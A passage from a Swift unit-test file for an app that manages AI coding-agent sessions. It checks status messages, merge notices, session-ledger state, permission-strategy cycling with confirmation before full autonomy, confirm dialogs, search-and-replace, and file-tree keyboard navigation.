            equals: "Squashing 6 of 6 · marvin/tab/z · 1s",
            "the last one does not overrun the total"
        )
    }

    runner.test("the slow phase says why it is slow") {
        // The commit runs the project's hooks. Without that sentence, minutes
        // of compile-and-test read as a hang — which is exactly what happened.
        runner.expect(
            line("committing", done: 6, total: 6, ms: 123_000),
            equals: "Committing — running the project's commit hooks · 2m 3s",
            "names the hooks"
        )
        runner.expect(
            line("pushing", current: "gitlab", ms: 14_000),
            equals: "Pushing to gitlab · 14s",
            "the push names its remote"
        )
        runner.expect(
            line("preparing", ms: 2_000),
            equals: "Cutting the integration branch · 2s",
            "the first phase is named too"
        )
    }

    runner.test("an unknown phase still carries elapsed time") {
        // An older client against a newer sidecar must degrade to a line that
        // still answers "is it moving", never to an empty row.
        runner.expect(line("teleporting", ms: 5_000), equals: "Working · 5s", "unknown phase")
        runner.expect(line("squashing", done: 0, total: 0, ms: 3_000), equals: "Squashing · 3s", "no total to count")
    }

    runner.test("a finished run reports its own summary, and never an empty line") {
        runner.expect(
            IntegrationJobStatus.finishedNotice(ok: true, summary: "  Squashed 6 branch(es) into one commit on mr/x. Pushed to gitlab.  "),
            equals: "Squashed 6 branch(es) into one commit on mr/x. Pushed to gitlab.",
            "trimmed summary"
        )
        runner.expect(IntegrationJobStatus.finishedNotice(ok: false, summary: ""), equals: "Integration failed.", "empty failure")
        runner.expect(IntegrationJobStatus.finishedNotice(ok: true, summary: "   "), equals: "Integration finished.", "empty success")
    }
}

// MARK: - PaneNotice (2026-09-11 — a failed merge that looked like a success)

runner.suite("pane-notice") {
    runner.test("the command MARVIN ran becomes detail, not the sentence") {
        let n = PaneNotice(
            kind: .error,
            text: "Merge of marvin/tab/feat-billing into main failed and was aborted: Command failed: git merge --no-ff -m Merge branch 'marvin/tab/feat-billing'"
        )
        runner.expect(
            n.headline,
            equals: "Merge of marvin/tab/feat-billing into main failed and was aborted.",
            "the sentence stops where the machine output starts"
        )
        runner.expect(n.detail?.hasPrefix("Command failed: git merge") == true, "the command is kept, below")
    }

    runner.test("a multi-line outcome keeps its first line as the sentence") {
        let n = PaneNotice(kind: .warning, text: "Merged 2 branch(es) into main.\nskipped marvin/tab/x: has no commits\nskipped marvin/tab/y: already merged")
        runner.expect(n.headline, equals: "Merged 2 branch(es) into main.", "first line")
        runner.expect(n.detail?.contains("skipped marvin/tab/y") == true, "the rest is detail")
    }

    runner.test("a one-line outcome has no detail and is punctuated") {
        let n = PaneNotice(kind: .success, text: "  Checkout removed  ")
        runner.expect(n.headline, equals: "Checkout removed.", "trimmed and closed")
        runner.expect(n.detail == nil, equals: true, "nothing below")
    }

    runner.test("an empty outcome still says something") {
        runner.expect(PaneNotice(kind: .error, text: "   ").headline, equals: "It failed.", "error")
        runner.expect(PaneNotice(kind: .success, text: "").headline, equals: "Done.", "success")
    }

    runner.test("an explicit headline and detail are kept as given") {
        let n = PaneNotice(kind: .success, headline: "Reclaimed 3 checkouts.", detail: "tab-a: merged")
        runner.expect(n.headline, equals: "Reclaimed 3 checkouts.", "headline")
        runner.expect(n.detail, equals: "tab-a: merged", "detail")
    }
}

// MARK: - Stopped turns and answered confirms (2026-09-11 review)

runner.suite("session-ledger-engine-restart") {
    // ADR-0146 — the engine can die and be back within seconds (ADR-0142), with
    // the app open. What the ledger learnt from the old process is not proof.
    func iso(_ s: String) -> Date { SessionLedger.parseISO(s)! }
    let turnStart = iso("2026-12-27T10:00:00.000Z")
    let engineStart = iso("2026-12-27T10:00:03.000Z")
    let now = iso("2026-12-27T10:00:04.000Z")
    let interrupted = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"s","state":"interrupted","pending":[],"lastTurn":{"turnId":"t","outcome":"interrupted"}}]}"#.utf8))!

    func midTurn() -> SessionLedger {
        var l = SessionLedger()
        l.apply(.registered(sessionId: "s", turnId: "t", kind: "human", startedAt: turnStart.timeIntervalSince1970 * 1000), now: turnStart)
        l.apply(.activity(sessionId: "s", turnId: "t", state: .tool, tool: "Bash"), now: turnStart)
        l.apply(.confirmPending(sessionId: "s", card: .init(turnId: "t", toolUseId: "u1", toolName: "Bash")), now: turnStart)
        return l
    }

    runner.test("a turn that began before the engine did is dropped, though it began seconds ago") {
        var l = midTurn()
        runner.expect(l.forgetTurns(engineStartedAt: engineStart), equals: ["s"], "named, so the open chat can settle")
        l.apply(snapshot: interrupted, now: now)
        runner.expect(l["s"]?.isLive, equals: false, "not working")
        runner.expect(l.needsYouCount, equals: 0, "the confirm died with the process")
        runner.expect(SessionRowStateDeriver.derive(l["s"]!), equals: SessionRowState.interrupted, "cut off")
        runner.expect(l["s"]?.activity == nil, "no tool shown")
    }

    runner.test("a turn the running engine started is left alone") {
        var l = midTurn()
        runner.expect(l.forgetTurns(engineStartedAt: iso("2026-12-27T09:00:00.000Z")), equals: [], "nothing lost")
        runner.expect(l["s"]?.isLive, equals: true, "still working")
        runner.expect(l.needsYouCount, equals: 1, "the confirm still waits")
    }

    runner.test("a turn with no known start is dropped only when the engine's start has changed") {
        var l = SessionLedger()
        l.apply(.confirmPending(sessionId: "s", card: .init(turnId: "t", toolUseId: "u1", toolName: "Bash")), now: turnStart)
        runner.expect(l.forgetTurns(engineStartedAt: iso("2026-12-27T09:00:00.000Z")), equals: [], "the first start seen proves nothing")
        runner.expect(l.forgetTurns(engineStartedAt: iso("2026-12-27T09:00:00.000Z")), equals: [], "the same engine")
        runner.expect(l.forgetTurns(engineStartedAt: engineStart), equals: ["s"], "another engine")
    }
}

runner.suite("session-ledger-stop-and-confirms") {
    let t0 = Date()

    runner.test("a stopped turn is neither a failure nor an interruption") {
        // A user Stop used to be recorded as `error`, so the tab sat in the
        // pane's Needs-you section under a red cross until you typed in it.
        var l = SessionLedger()
        let rows = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"s","state":"idle","lastTurn":{"turnId":"t","outcome":"stopped"}}]}"#.utf8))!
        l.apply(snapshot: rows, now: t0)
        runner.expect(l["s"]?.interrupted, equals: false, "no resume affordance for something you stopped")
        runner.expect(SessionRowStateDeriver.derive(l["s"]!), equals: SessionRowState.idle, "not in Needs you")
    }

    runner.test("a real failure still reads as failed, and a restart still offers resume") {
        var l = SessionLedger()
        let err = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"e","state":"idle","lastTurn":{"turnId":"t","outcome":"error"}}]}"#.utf8))!
        l.apply(snapshot: err, now: t0)
        runner.expect(SessionRowStateDeriver.derive(l["e"]!), equals: SessionRowState.failed, "a real failure is still red")

        let cut = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"i","state":"idle","lastTurn":{"turnId":"t","outcome":"interrupted"}}]}"#.utf8))!
        l.apply(snapshot: cut, now: t0)
        runner.expect(l["i"]?.interrupted, equals: true, "a restart is still resumable")
    }

    runner.test("a snapshot composed before the answer does not put the question back") {
        var l = SessionLedger()
        l.apply(.confirmPending(sessionId: "s3", card: .init(turnId: "t1", toolUseId: "u1", toolName: "Bash")), now: t0)
        runner.expect(l["s3"]?.needsYou, equals: 1, "asked")
        l.apply(.confirmResolved(sessionId: "s3", turnId: "t1", toolUseId: "u1"), now: t0.addingTimeInterval(1))
        runner.expect(l["s3"]?.needsYou, equals: 0, "answered")

        let stale = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"s3","state":"needs-you","pending":[{"turnId":"t1","toolUseId":"u1","toolName":"Bash"}]}]}"#.utf8))!
        l.apply(snapshot: stale, now: t0.addingTimeInterval(2), graceSeconds: 5)
        runner.expect(l["s3"]?.needsYou, equals: 0, "the dock badge does not re-light")

        // Past the window the same id pending again is a NEW question.
        l.apply(snapshot: stale, now: t0.addingTimeInterval(600), graceSeconds: 5)
        runner.expect(l["s3"]?.needsYou, equals: 1, "a later ask is real")
    }
}

// MARK: - PaneChrome (ADR-0114 — one vocabulary for seven panes)

runner.suite("pane-chrome") {
    runner.test("empty-state copy is data, in one register") {
        // Three registers existed: "(empty tree)", "Open a project to see its
        // skills.", and "No runs yet." The first reads as debug output left in
        // by mistake, which is the one thing an empty state must never do.
        let noProject = PaneEmptyState.noProject("sessions")
        runner.expect(noProject.headline, equals: "No project open", "headline is a state, not a parenthesis")
        runner.expect(noProject.hint, equals: "Open a project to see its sessions.", "the hint names the way out")
        runner.expect(noProject.symbol, equals: "folder", "and carries a glyph")

        runner.expect(PaneEmptyState.noProject("changes").hint, equals: "Open a project to see its changes.", "each pane names its own subject")
        runner.expect(PaneEmptyState.notARepo().headline, equals: "Not a git repository", "no parentheses")
        runner.expect(PaneEmptyState.nothingYet("runs").headline, equals: "No runs yet", "nothing-yet is not a failure")
    }

    runner.test("a no-results state quotes the query back") {
        runner.expect(PaneEmptyState.noResults(query: "TODO").headline, equals: "No results for “TODO”", "the query is usually the bug")
        runner.expect(PaneEmptyState.noResults(query: "  spaced  ").headline, equals: "No results for “spaced”", "trimmed")
        runner.expect(PaneEmptyState.noResults(query: "   ").headline, equals: "No results", "an empty query does not render empty quotes")
    }

    runner.test("a count badge is a glance, not a readout") {
        runner.expect(PaneBadge.text(0), equals: "0", "zero renders")
        runner.expect(PaneBadge.text(7), equals: "7", "small counts exact")
        runner.expect(PaneBadge.text(999), equals: "999", "the last exact one")
        runner.expect(PaneBadge.text(1000), equals: "999+", "clamped — a four-digit badge truncates its own section title")
        runner.expect(PaneBadge.text(41273), equals: "999+", "and stays clamped")
        runner.expect(PaneBadge.text(-3), equals: "0", "never negative")
        runner.expect(PaneBadge.shows(0), equals: false, "zero is the empty state's job, not a badge's")
        runner.expect(PaneBadge.shows(1), equals: true, "one is worth showing")
    }

    runner.test("header actions collapse by count, predictably") {
        // Decided by count, never by measuring the container: a GeometryReader
        // that re-enters layout to decide layout is the ADR-0062 oscillation,
        // and a rule a person can predict beats one that is pixel-perfect.
        runner.expect(PaneHeaderOverflow.plan(actionCount: 0), equals: PaneHeaderOverflow.Plan.inline, "nothing to place")
        runner.expect(PaneHeaderOverflow.plan(actionCount: 1), equals: PaneHeaderOverflow.Plan.inline, "one keeps its label")
        runner.expect(PaneHeaderOverflow.plan(actionCount: 2), equals: PaneHeaderOverflow.Plan.inline, "two still fit beside a title")
        runner.expect(PaneHeaderOverflow.plan(actionCount: 3), equals: PaneHeaderOverflow.Plan.iconOnly, "three drop their labels")
        runner.expect(PaneHeaderOverflow.plan(actionCount: 4), equals: PaneHeaderOverflow.Plan.iconOnly, "four still all visible")
        // Practice's header: five actions, which is what truncated "Run now"
        // into "Run no…" on a real narrow sidebar.
        runner.expect(PaneHeaderOverflow.plan(actionCount: 5), equals: PaneHeaderOverflow.Plan.iconOnlyPlusMenu(visible: 3), "five overflow")
        runner.expect(PaneHeaderOverflow.plan(actionCount: 9), equals: PaneHeaderOverflow.Plan.iconOnlyPlusMenu(visible: 3), "and nine overflow the same way")
    }

    runner.test("a failure never dismisses itself") {
        // The bug: "Installed X" and "Install failed: HTTP 500" shared one
        // strip, one icon and one 3-second timer, so the message that mattered
        // was the one guaranteed to vanish unread.
        runner.expect(PaneNotice(kind: .success, text: "Installed").isSticky, equals: false, "success may leave")
        runner.expect(PaneNotice(kind: .info, text: "Nothing to reclaim").isSticky, equals: false, "info may leave")
        runner.expect(PaneNotice(kind: .warning, text: "Stopped at x").isSticky, equals: true, "a warning waits")
        runner.expect(PaneNotice(kind: .error, text: "Install failed").isSticky, equals: true, "an error waits")
        runner.expect(PaneNotice(kind: .success, text: "x").dismissal, equals: PaneNotice.Dismissal.auto(3), "success reads for three seconds")
        runner.expect(PaneNotice(kind: .error, text: "x").dismissal, equals: PaneNotice.Dismissal.sticky, "an error reads until dismissed")
    }
}

// MARK: - Integration notice kind (ADR-0114 M6)

runner.suite("integration-notice-kind") {
    // A merge outcome arrives as a sentence, not a status code, and it used
    // to render as 9.5pt tertiary text either way — so "Merged x into main"
    // and "could not commit the worktree" looked identical (2026-09-11).
    func kind(_ s: String) -> PaneNotice.Kind { PaneNotice.kind(forOutcome: s) }

    runner.test("what went wrong reads as an error") {
        runner.expect(kind("Merge all failed: bad ref"), equals: PaneNotice.Kind.error, "failed")
        runner.expect(kind("could not commit the worktree"), equals: PaneNotice.Kind.error, "could not")
        runner.expect(kind("Switch refused — the tree is dirty"), equals: PaneNotice.Kind.error, "refused")
    }

    runner.test("what half-worked reads as a warning") {
        runner.expect(kind("marvin/tab/x conflicts with main in Job.java"), equals: PaneNotice.Kind.warning, "conflict")
        runner.expect(kind("Merged 2. Stopped at marvin/tab/y"), equals: PaneNotice.Kind.warning, "stopped at")
        runner.expect(kind("Squashed 1 branch. Not pushed — it stopped at x"), equals: PaneNotice.Kind.warning, "not pushed")
    }

    runner.test("what worked reads as a success") {
        runner.expect(kind("Merged marvin/tab/x into main (2 commits, 9 files). Not pushed."), equals: PaneNotice.Kind.warning, "'not pushed' is load-bearing and wins")
        runner.expect(kind("Sync started: marvin/tab/x ← main"), equals: PaneNotice.Kind.success, "sync started")
        runner.expect(kind("Reclaimed 3 checkouts."), equals: PaneNotice.Kind.success, "reclaimed")
    }
}

// MARK: - Permission strategy cycle (ADR-0115)

runner.suite("permission-strategy-cycle") {
    runner.test("cycling walks toward autonomy, never landing on full by accident") {
        // gated → auto → full → gated. Forward is always "more autonomous", so
        // the dangerous posture is never one stray click away from the safest.
        runner.expect(PermissionStrategyChoice.gated.next, equals: PermissionStrategyChoice.auto, "gated opens up to auto")
        runner.expect(PermissionStrategyChoice.auto.next, equals: PermissionStrategyChoice.full, "auto opens up to full")
        runner.expect(PermissionStrategyChoice.full.next, equals: PermissionStrategyChoice.gated, "full wraps back to the safest")
    }

    runner.test("an unknown strategy cycles to gated, not to full") {
        // A stale or hand-edited default must never widen permissions.
        runner.expect(PermissionStrategyChoice.parse(""), equals: PermissionStrategyChoice.gated, "empty resolves to the safest")
        runner.expect(PermissionStrategyChoice.parse("bypass"), equals: PermissionStrategyChoice.gated, "unknown resolves to the safest")
        runner.expect(PermissionStrategyChoice.parse("full"), equals: PermissionStrategyChoice.full, "a known one round-trips")
    }

    runner.test("only full waives containment") {
        runner.expect(PermissionStrategyChoice.full.skipsContainmentConfirms, equals: true, "full waives")
        runner.expect(PermissionStrategyChoice.auto.skipsContainmentConfirms, equals: false, "auto does not")
        runner.expect(PermissionStrategyChoice.gated.skipsContainmentConfirms, equals: false, "nor gated")
    }

    runner.test("the help says what full auto stops asking, and what it does not") {
        let h = PermissionStrategyChoice.full.help
        runner.expect(h.contains("shared checkout"), "names what it will touch")
        runner.expect(h.contains("CI minutes"), "names what still asks")
        runner.expect(PermissionStrategyChoice.full.label, equals: "full auto", "two words, so it cannot be misread as auto")
    }

    // Audit C2: one click on the pill escalated auto → full auto, waiving the
    // containment confirms, with no question. Entering full asks; leaving never does.
    runner.test("only a step INTO full auto asks first") {
        runner.expect(PermissionStrategyChoice.full.needsConfirmation(from: .auto), equals: true, "auto → full asks")
        runner.expect(PermissionStrategyChoice.full.needsConfirmation(from: .gated), equals: true, "gated → full asks")
        runner.expect(PermissionStrategyChoice.full.needsConfirmation(from: .full), equals: false, "already there")
        runner.expect(PermissionStrategyChoice.auto.needsConfirmation(from: .gated), equals: false, "gated → auto is the normal step")
        runner.expect(PermissionStrategyChoice.gated.needsConfirmation(from: .full), equals: false, "tightening never asks")
    }

    runner.test("the confirmation names what full auto waives and what still asks") {
        let m = PermissionStrategyChoice.full.entryWarning
        runner.expect(m.contains("shared checkout"), "names what it will touch")
        runner.expect(m.contains("CI minutes"), "names what still asks")
        runner.expect(PermissionStrategyChoice.auto.entryWarning, equals: "", "no warning for a posture that waives nothing extra")
    }
}

// MARK: - Destructive defaults and confirms (audit W2, K1, K2)

runner.suite("confirm-policy") {
    runner.test("Return cancels a danger git sheet and confirms the rest") {
        runner.expect(GitConfirmPolicy.defaultButton(severity: "danger"), equals: ConfirmDefaultButton.cancel, "discard / force-push: Cancel is default")
        runner.expect(GitConfirmPolicy.defaultButton(severity: "warn"), equals: ConfirmDefaultButton.confirm, "warn keeps Return = confirm")
        runner.expect(GitConfirmPolicy.defaultButton(severity: "info"), equals: ConfirmDefaultButton.confirm, "info keeps Return = confirm")
        runner.expect(GitConfirmPolicy.defaultButton(severity: nil), equals: ConfirmDefaultButton.confirm, "unknown severity is treated as warn")
    }

    runner.test("reject asks for a file or everything, not for one hunk") {
        runner.expect(ReviewRejectScope.all(files: 4).needsConfirmation, equals: true, "reject all asks")
        runner.expect(ReviewRejectScope.file(path: "a/b.swift").needsConfirmation, equals: true, "reject file asks")
        runner.expect(ReviewRejectScope.hunk.needsConfirmation, equals: false, "one hunk does not")
    }

    runner.test("the reject prompt names its reach") {
        runner.expect(ReviewRejectScope.all(files: 1).title, equals: "Reject changes in 1 file?", "singular")
        runner.expect(ReviewRejectScope.all(files: 3).title, equals: "Reject changes in 3 files?", "plural")
        runner.expect(ReviewRejectScope.file(path: "src/deep/Thing.swift").title, equals: "Reject changes to Thing.swift?", "file name, not the path")
        runner.expect(ReviewRejectScope.file(path: "x").message.contains("uncommitted edits are kept"), "says whose edits survive")
    }

    runner.test("closing a dirty sheet asks; a clean one closes") {
        runner.expect(UnsavedCloseDecision.decide(isDirty: true), equals: UnsavedCloseDecision.askDiscard, "unsaved body edit")
        runner.expect(UnsavedCloseDecision.decide(isDirty: false), equals: UnsavedCloseDecision.close, "nothing to lose")
    }
}

// MARK: - Replace All agrees with search (audit L6)

runner.suite("replace-pattern") {
    func replaced(_ text: String, _ q: String, _ r: String, regex: Bool = false, word: Bool = false, cs: Bool = false) -> String {
        let p = ReplacePattern.make(query: q, replacement: r, useRegex: regex, wholeWord: word, caseSensitive: cs)
        return (try? p.apply(to: text)) ?? "<error>"
    }

    runner.test("whole word leaves identifiers that merely contain the query") {
        runner.expect(replaced("foo foobar food foo()", "foo", "bar", word: true), equals: "bar foobar food bar()", "only the standalone word")
        runner.expect(replaced("foo foobar food", "foo", "bar", word: false), equals: "bar barbar bard", "without the flag substrings go too")
    }

    runner.test("whole word works for a query that starts or ends with a symbol") {
        runner.expect(replaced("@foo x@foo", "@foo", "@bar", word: true), equals: "@bar x@foo", "no word boundary before @ is fine, a word char before it is not")
    }

    runner.test("a literal query is not a pattern") {
        runner.expect(replaced("a.b axb", "a.b", "Z"), equals: "Z axb", "the dot is a dot")
        runner.expect(replaced("price", "price", "$1"), equals: "$1", "a $ in the replacement stays a $")
    }

    runner.test("case follows the Aa toggle") {
        runner.expect(replaced("Foo foo", "foo", "x", cs: true), equals: "Foo x", "case sensitive")
        runner.expect(replaced("Foo foo", "foo", "x", cs: false), equals: "x x", "case insensitive")
    }

    runner.test("regex mode keeps the pattern and the template as typed") {
        runner.expect(replaced("a1 b22", "[a-z](\\d+)", "<$1>", regex: true), equals: "<1> <22>", "capture groups")
        runner.expect(replaced("a1 xa1", "[a-z]\\d", "Q", regex: true, word: true), equals: "Q xa1", "whole word wraps a regex too")
    }

    runner.test("an invalid regex throws instead of rewriting") {
        let p = ReplacePattern.make(query: "(", replacement: "x", useRegex: true, wholeWord: false, caseSensitive: true)
        var threw = false
        do { _ = try p.apply(to: "(") } catch { threw = true }
        runner.expect(threw, "no silent no-op that looks like success")
    }
}

// MARK: - Files tree keyboard navigation (audit L2)

runner.suite("file-tree-navigation") {
    // /p/src (open) { a.swift, ui (open) { v.swift } , b.swift }, /p/z.txt
    let tree = [
        FileNode(name: "src", path: "/p/src", type: "dir", children: [
            FileNode(name: "a.swift", path: "/p/src/a.swift", type: "file", children: nil),
            FileNode(name: "ui", path: "/p/src/ui", type: "dir", children: [
                FileNode(name: "v.swift", path: "/p/src/ui/v.swift", type: "file", children: nil),
            ]),
        ]),
        FileNode(name: "z.txt", path: "/p/z.txt", type: "file", children: nil),
    ]
    let open: Set<String> = ["/p/src", "/p/src/ui"]
    let rows = flattenFileTree(tree, expanded: open)
    // rows: src, a.swift, ui, v.swift, z.txt
    func nav(_ sel: String?, _ key: FileTreeKey, _ r: [FileTreeDisplayRow] = rows) -> FileTreeNavigation {
        fileTreeNavigate(rows: r, selectedPath: sel, key: key)
    }

    runner.test("down and up walk the visible rows and stop at the ends") {
        runner.expect(nav("/p/src", .down), equals: .select("/p/src/a.swift"), "down from a folder enters its first child row")
        runner.expect(nav("/p/src/ui/v.swift", .down), equals: .select("/p/z.txt"), "down leaves a folder to the next row")
        runner.expect(nav("/p/z.txt", .down), equals: .none, "no row past the last")
        runner.expect(nav("/p/z.txt", .up), equals: .select("/p/src/ui/v.swift"), "up")
        runner.expect(nav("/p/src", .up), equals: .none, "no row above the first")
    }

    runner.test("with nothing selected, down picks the first row and up the last") {
        runner.expect(nav(nil, .down), equals: .select("/p/src"), "first")
        runner.expect(nav(nil, .up), equals: .select("/p/z.txt"), "last")
        runner.expect(nav("/gone", .down), equals: .select("/p/src"), "a selection no longer listed is treated as none")
    }

    runner.test("right opens a closed folder, then steps into it") {
        let closed = flattenFileTree(tree, expanded: [])
        runner.expect(nav("/p/src", .right, closed), equals: .expand("/p/src"), "closed folder opens")
        runner.expect(nav("/p/src", .right), equals: .select("/p/src/a.swift"), "open folder: into the first child")
        runner.expect(nav("/p/z.txt", .right), equals: .none, "a file has nothing to open")
    }

    runner.test("left closes an open folder, otherwise climbs to the parent") {
        runner.expect(nav("/p/src/ui", .left), equals: .collapse("/p/src/ui"), "open folder closes")
        runner.expect(nav("/p/src/ui/v.swift", .left), equals: .select("/p/src/ui"), "a file climbs to its folder")
        runner.expect(nav("/p/src/a.swift", .left), equals: .select("/p/src"), "and so does its sibling")
        runner.expect(nav("/p/z.txt", .left), equals: .none, "a root-level file has no parent")
    }

    runner.test("home and end jump to the ends") {
        runner.expect(nav("/p/src/a.swift", .home), equals: .select("/p/src"), "home")
        runner.expect(nav("/p/src/a.swift", .end), equals: .select("/p/z.txt"), "end")
        runner.expect(nav(nil, .down, []), equals: .none, "an empty tree has nowhere to go")
    }
}

// MARK: - Return in the composer, mid-IME (audit C1)

runner.suite("composer-return") {
    func d(_ code: UInt16 = 36, shift: Bool = false, option: Bool = false, marked: Bool = false) -> ComposerReturn {
        ComposerReturn.decide(keyCode: code, shift: shift, option: option, hasMarkedText: marked)
    }

    runner.test("Return submits, Shift/Option+Return is a newline") {
        runner.expect(d(), equals: .submit, "plain Return")
        runner.expect(d(shift: true), equals: .newline, "Shift+Return")
        runner.expect(d(option: true), equals: .newline, "Option+Return")
    }

    runner.test("Return while an input method is composing belongs to the input method") {
        // Confirming a CJK / accent composition must not send a half-typed message.
        runner.expect(d(marked: true), equals: .deferToInputMethod, "composition in progress")
        runner.expect(d(shift: true, marked: true), equals: .deferToInputMethod, "even with Shift held")
    }

    runner.test("other keys are not Return") {
        runner.expect(d(0), equals: .notReturn, "a letter")
        runner.expect(d(0, marked: true), equals: .notReturn, "a letter mid-composition goes to the input method on its own")
    }

    runner.test("an editor in front of a consent button never submits on Return (ADR-0128)") {
        let noSubmit = ComposerReturn.decide(keyCode: 36, shift: false, option: false, hasMarkedText: false, returnSubmits: false)
        runner.expect(noSubmit, equals: .newline, "plain Return is a newline")
        runner.expect(ComposerReturn.decide(keyCode: 36, shift: false, option: false, hasMarkedText: true, returnSubmits: false),
                      equals: .deferToInputMethod, "an IME composition still owns Return")
    }
}

// MARK: - New-tab Edit… sheet: narrowing options only (ADR-0128 §5)

runner.suite("new-tab-edit-narrowing") {
    typealias E = SupervisorNewTabEdit

    runner.test("strategy: the proposal and every narrower one, never wider (posture.ts STRATEGY_ORDER)") {
        runner.expect(E.strategies(proposed: "full"), equals: ["full", "auto", "gated"], "from full")
        runner.expect(E.strategies(proposed: "auto"), equals: ["auto", "gated"], "auto never offers full")
        runner.expect(E.strategies(proposed: "gated"), equals: ["gated"], "nothing narrower than gated")
        runner.expect(E.strategies(proposed: ""), equals: [], "unknown: nothing offered")
    }

    runner.test("mode: Agent narrows to Plan or Ask; Plan and Ask stay put (judged by the advisor's price)") {
        runner.expect(E.modes(proposed: "agent"), equals: ["agent", "plan", "ask"], "from agent")
        runner.expect(E.modes(proposed: "plan"), equals: ["plan"], "plan never offers agent or ask")
        runner.expect(E.modes(proposed: "ask"), equals: ["ask"], "ask never offers agent or plan")
    }

    runner.test("effort: the proposal and lower; unknown offers nothing") {
        runner.expect(E.efforts(proposed: "high"), equals: ["high", "medium", "low"], "from high")
        runner.expect(E.efforts(proposed: "max"), equals: ["max", "xhigh", "high", "medium", "low"], "from max")
        runner.expect(E.efforts(proposed: "low"), equals: ["low"], "from low")
        runner.expect(E.efforts(proposed: ""), equals: [], "not stated")
        runner.expect(E.efforts(proposed: "max", available: ["low", "high"]), equals: ["max", "high", "low"], "only what the model has, and the proposed one")
    }

    runner.test("delegation: answer-questions → observe → off, only lowered") {
        runner.expect(E.delegations(proposed: "answer-questions"), equals: ["answer-questions", "observe", "off"], "from answer-questions")
        runner.expect(E.delegations(proposed: "observe"), equals: ["observe", "off"], "observe never offers answer-questions")
        runner.expect(E.delegations(proposed: "off"), equals: ["off"], "off stays off")
    }

    runner.test("model: no pricier when priced, no higher tier when unpriced, else only the proposal") {
        let tiered: [E.CatalogModel] = [.init(id: "o", displayName: "O", tier: "opus"), .init(id: "s", displayName: "S", tier: "sonnet"),
                                        .init(id: "h", displayName: "H", tier: "haiku"), .init(id: "x", displayName: "X", tier: "other")]
        runner.expect(E.models(proposed: "o", catalog: tiered).map(\.id), equals: ["o", "s", "h"], "opus offers sonnet and haiku, not an unranked tier")
        runner.expect(E.models(proposed: "s", catalog: tiered).map(\.id), equals: ["s", "h"], "sonnet never offers opus")
        runner.expect(E.models(proposed: "h", catalog: tiered).map(\.id), equals: ["h"], "haiku offers nothing else")
        let costlier = tiered + [.init(id: "f", displayName: "F", tier: "fable")]
        runner.expect(E.models(proposed: "o", catalog: costlier).map(\.id), equals: ["o", "s", "h"], "opus never offers fable")
        runner.expect(E.models(proposed: "f", catalog: costlier).map(\.id), equals: ["f", "o", "s", "h"], "fable offers every tier below")
        let priced: [E.CatalogModel] = [.init(id: "a", displayName: "A", tier: "other", promptPrice: 0.00001),
                                        .init(id: "b", displayName: "B", tier: "other", promptPrice: 0.000003),
                                        .init(id: "c", displayName: "C", tier: "other", promptPrice: 0.00002),
                                        .init(id: "u", displayName: "U", tier: "haiku")]
        runner.expect(E.models(proposed: "a", catalog: priced).map(\.id), equals: ["a", "b"], "cheaper only; pricier and unpriced are wider")
        runner.expect(E.models(proposed: "gone", catalog: priced).map(\.id), equals: ["gone"], "a model the catalogue lacks: only itself")
        runner.expect(E.models(proposed: "o", catalog: []).map(\.id), equals: ["o"], "no catalogue yet: only the proposal")
    }

    let item = SupervisorInboxItem(
        id: "i", createdAt: "2026-10-31T10:00:00Z", sessionId: nil, kind: "new-tab",
        escalatedBecause: .init(code: "human-only", label: "Only you can open a tab"),
        rawAct: .init(toolName: "new_session", input: .object(["title": .string(" Retry backoff ")]), summary: "Open a new tab"),
        actions: [],
        newTab: .init(firstMessage: "Do the thing", title: " Retry backoff ", posture: .init(model: "o", effort: "high", strategy: "full", mode: "agent"),
                      delegation: "answer-questions"))

    runner.test("the proposed fields are read from the card") {
        let f = E.Fields(item)
        runner.expect(f.title, equals: "Retry backoff", "title trimmed")
        runner.expect(f.delegation, equals: "answer-questions", "delegation")
        runner.expect(f.strategy, equals: "full", "strategy")
        let bare = SupervisorInboxItem(id: "j", createdAt: "2026-10-31T10:00:00Z", sessionId: nil, kind: "new-tab",
                                       escalatedBecause: .init(code: "human-only", label: "x"), actions: [],
                                       newTab: .init(firstMessage: "m"))
        runner.expect(E.Fields(bare).delegation, equals: "off", "no delegation on the card: the server's default, off")
        runner.expect(E.Fields(bare).mode, equals: "agent", "no mode: agent, as the server reads it")
    }

    runner.test("edits: the first message always, the rest only when changed, posture under the server's keys") {
        let proposed = E.Fields(item)
        let same = E.edits(proposed: proposed, chosen: proposed)
        runner.expect(Set(same.keys), equals: ["firstMessage"], "unchanged: only the first message")
        var c = proposed
        c.firstMessage = "  Do the other thing\n"
        c.title = "Backoff"
        c.delegation = "observe"
        c.strategy = "gated"
        c.mode = "plan"
        c.model = "s"
        c.effort = "low"
        let e = E.edits(proposed: proposed, chosen: c)
        runner.expect(e["firstMessage"] as? String ?? "", equals: "Do the other thing", "trimmed")
        runner.expect(e["title"] as? String ?? "", equals: "Backoff", "title")
        runner.expect(e["delegation"] as? String ?? "", equals: "observe", "delegation")
        let p = e["posture"] as? [String: Any] ?? [:]
        runner.expect(Set(p.keys), equals: ["permissionStrategy", "mode", "model", "thinkingMode"], "patch keys validatePosturePatch accepts")
        runner.expect(p["thinkingMode"] as? String ?? "", equals: "low", "effort is thinkingMode")
    }

    runner.test("sheet size: 70 % of the window, at least the minimum, never past the window, the remembered size wins") {
        let typical = E.sheetSize(window: CGSize(width: 1440, height: 900), remembered: nil)
        runner.expect(typical, equals: CGSize(width: 1008, height: 630), "70 % of 1440×900")
        let narrow = E.sheetSize(window: CGSize(width: 700, height: 500), remembered: nil)
        runner.expect(narrow, equals: E.minSize, "a small window: the minimum")
        let kept = E.sheetSize(window: CGSize(width: 1440, height: 900), remembered: CGSize(width: 800, height: 700))
        runner.expect(kept, equals: CGSize(width: 800, height: 700), "remembered")
        let clamped = E.sheetSize(window: CGSize(width: 1000, height: 700), remembered: CGSize(width: 1400, height: 900))
        runner.expect(clamped, equals: CGSize(width: 960, height: 660), "a remembered size larger than this window is clamped to it")
    }
}

// MARK: - Git status colours meet contrast in both appearances (audit L4)

runner.suite("git-status-palette") {
    let lightSurfaces = ["FFFFFF", "F3F3F3", "F7F7F7", "F0F0F0", "E4E6F1"]  // content, chrome, inset, row-hover, row-selected
    let darkSurfaces = ["1F1F1F", "181818", "262626", "2A2D2E", "37373D"]

